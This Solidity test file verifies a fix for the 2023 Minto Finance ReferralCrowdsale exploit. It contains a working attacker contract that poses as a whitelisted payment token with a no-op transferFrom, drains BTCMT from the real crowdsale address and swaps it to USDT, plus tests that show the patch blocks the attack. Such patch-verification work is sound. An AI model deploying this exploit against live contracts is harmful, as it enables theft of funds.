// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.9;

import "forge-std/Test.sol";

// Patch verification for the Minto Finance ReferralCrowdsale exploit (BSC, July 2023).
//
// The fix (patch/fix.diff): the `paymentsTokens.contains(payToken)` whitelist check moves from
// the last `else` branch of buyTokens() into _buy(), which every paid purchase goes through.
// This is the change Minto shipped in its redeployed ReferralCrowdsale implementation
// (0x6afe59db0cbfb23cc77a60dd103940eb6d05d7a2). The patched runtime in patch/runtime/<address>.hex
// is the patched source (patch/src/ReferralCrowdsale.sol) compiled with the on-chain contract's
// exact compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode. It is etched over the vulnerable
// implementation behind the crowdsale proxy.
//
// Run: _shared/run_poc.sh 2023-07-MintoFinance_exp --match-path test/MintoFinance_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IReferralCrowdsale {
    struct LinkParameters {
        bytes32 linkHash;
        address linkFather;
        address linkSon;
        uint256 fatherPercent;
        bytes linkSignature;
    }

    struct PurchaseParameters {
        bool give;
        bool lockedPurchase;
        address paymentToken;
        uint256 usdtAmount;
        uint256 btcmtAmount;
        uint256 lockIndex;
        uint256 expirationTime;
        bytes buySignature;
    }

    function buyTokens(LinkParameters memory linkParams, PurchaseParameters memory purchaseParams) external;
    function getPrice(uint256 payAmount, bool locked, uint256 lockedIndex) external view returns (uint256);
    function getUserBonusPercent(address user) external view returns (uint256);
}

interface IPancakeV3Router {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams memory params) external payable returns (uint256 amountOut);
}

address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant BTCMT = 0x410a56541bD912F9B60943fcB344f1E3D6F09567;
address constant CROWDSALE = 0xDbF1C56b2aD121Fe705f9b68225378aa6784f3e5; // proxy
address constant CROWDSALE_IMPL = 0x0D116ed40831FEF8E21EcE57C8455ae3B1e4041B; // vulnerable logic
address constant ROUTER = 0x13f4EA83D0bd40E75C8222255bc855a974568Dd4;
bytes32 constant LINK = 0xc69c51e039668f688f28f427c63cd60aa986f8ce1546039e6a302fb721473814;

/// The DeFiHackLabs attack from test/MintoFinance_exp.sol, moved into its own contract (it is
/// its own fake payment token) so it can run against both versions.
contract MintoAttacker {
    function run() external {
        IReferralCrowdsale.LinkParameters memory linkParams;
        IReferralCrowdsale.PurchaseParameters memory purchaseParams;
        linkParams.linkHash = LINK;
        purchaseParams.paymentToken = address(this);
        purchaseParams.usdtAmount = 12_100e18;
        IReferralCrowdsale(CROWDSALE).buyTokens(linkParams, purchaseParams);

        uint256 balance = IERC20Like(BTCMT).balanceOf(address(this));
        IERC20Like(BTCMT).approve(ROUTER, type(uint256).max);
        IPancakeV3Router.ExactInputSingleParams memory p;
        p.tokenIn = BTCMT;
        p.tokenOut = USDT;
        p.fee = uint24(100);
        p.recipient = address(this);
        p.amountIn = balance;
        IPancakeV3Router(ROUTER).exactInputSingle(p);
    }

    /// The fake payment: returns true, moves nothing.
    function transferFrom(address, address, uint256) external pure returns (bool) {
        return true;
    }
}

contract MintoFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x0d116ed40831fef8e21ece57c8455ae3b1e4041b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 30_214_253);
        vm.label(CROWDSALE, "ReferralCrowdsale(proxy)");
        vm.label(CROWDSALE_IMPL, "ReferralCrowdsale(impl)");
        vm.label(BTCMT, "BTCMT");
        vm.label(USDT, "USDT");
    }

    function _applyPatch() internal {
        vm.etch(CROWDSALE_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attacker takes 14,724.10 BTCMT for free and dumps it.
    function test_vulnerable_freeBtcmtDrained() public {
        uint256 saleBefore = IERC20Like(BTCMT).balanceOf(CROWDSALE);
        MintoAttacker attacker = new MintoAttacker();
        attacker.run();
        uint256 saleLost = saleBefore - IERC20Like(BTCMT).balanceOf(CROWDSALE);
        uint256 profit = IERC20Like(USDT).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: crowdsale BTCMT lost", saleLost, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT", profit, 18);
        assertGt(saleLost, 14_700e18, "crowdsale should be drained");
        assertGt(profit, 9_600e18, "attacker should profit");
    }

    /// Patched: the same attack reverts with "Wrong paymentToken" and nothing leaves the crowdsale.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 saleBefore = IERC20Like(BTCMT).balanceOf(CROWDSALE);
        uint256 saleUsdtBefore = IERC20Like(USDT).balanceOf(CROWDSALE);
        MintoAttacker attacker = new MintoAttacker();

        vm.expectRevert(bytes("Wrong paymentToken"));
        attacker.run();

        emit log_named_decimal_uint("patched: crowdsale BTCMT before", saleBefore, 18);
        emit log_named_decimal_uint("patched: crowdsale BTCMT after", IERC20Like(BTCMT).balanceOf(CROWDSALE), 18);
        assertEq(IERC20Like(BTCMT).balanceOf(CROWDSALE), saleBefore, "crowdsale keeps its BTCMT");
        assertEq(IERC20Like(USDT).balanceOf(CROWDSALE), saleUsdtBefore, "crowdsale USDT unchanged");
        assertEq(IERC20Like(BTCMT).balanceOf(address(attacker)), 0, "attacker gets no BTCMT");
        assertEq(IERC20Like(USDT).balanceOf(address(attacker)), 0, "attacker gets no USDT");
    }

    /// Patched: an honest buyer paying in whitelisted USDT on the same manual-price path still
    /// receives BTCMT at 0.83 USDT/BTCMT plus the link's bonus, and the USDT reaches the crowdsale.
    function test_patched_usdtPurchaseStillWorks() public {
        _applyPatch();
        // The sparse fork state (anvil_state.json) never captured the crowdsale's payment-token
        // whitelist, because the vulnerable run never read it. Restore the real entry for USDT:
        // paymentsTokens is an EnumerableSet.AddressSet at slot 11 (_values) / 12 (_indexes);
        // `cast storage 0xDbF1C56b... <slot> --block 30214253` on a BSC archive node returns
        // _indexes[USDT] = 1 (USDT is _values[0]; BUSD is _values[1]).
        vm.store(CROWDSALE, keccak256(abi.encode(bytes32(uint256(uint160(USDT))), uint256(12))), bytes32(uint256(1)));

        address alice = makeAddr("alice");
        uint256 pay = 100e18;
        deal(USDT, alice, pay);

        uint256 buyAmount = IReferralCrowdsale(CROWDSALE).getPrice(pay, false, 0);
        assertEq(buyAmount, (pay * 1e18) / 0.83e18, "manual price 0.83");
        uint256 saleBtcmtBefore = IERC20Like(BTCMT).balanceOf(CROWDSALE);
        uint256 saleUsdtBefore = IERC20Like(USDT).balanceOf(CROWDSALE);

        IReferralCrowdsale.LinkParameters memory linkParams;
        IReferralCrowdsale.PurchaseParameters memory purchaseParams;
        linkParams.linkHash = LINK;
        purchaseParams.paymentToken = USDT;
        purchaseParams.usdtAmount = pay;

        vm.startPrank(alice);
        IERC20Like(USDT).approve(CROWDSALE, pay);
        IReferralCrowdsale(CROWDSALE).buyTokens(linkParams, purchaseParams);
        vm.stopPrank();

        uint256 got = IERC20Like(BTCMT).balanceOf(alice);
        emit log_named_decimal_uint("patched: alice paid USDT", pay, 18);
        emit log_named_decimal_uint("patched: alice got BTCMT", got, 18);
        assertGe(got, buyAmount, "alice receives at least the priced BTCMT");
        assertLe(got, (buyAmount * 101) / 100 + 1, "plus at most the 1% bonus");
        assertEq(IERC20Like(USDT).balanceOf(alice), 0, "alice paid");
        assertEq(IERC20Like(USDT).balanceOf(CROWDSALE), saleUsdtBefore + pay, "crowdsale collected USDT");
        assertLe(IERC20Like(BTCMT).balanceOf(CROWDSALE), saleBtcmtBefore - buyAmount, "BTCMT left the crowdsale");
    }
}
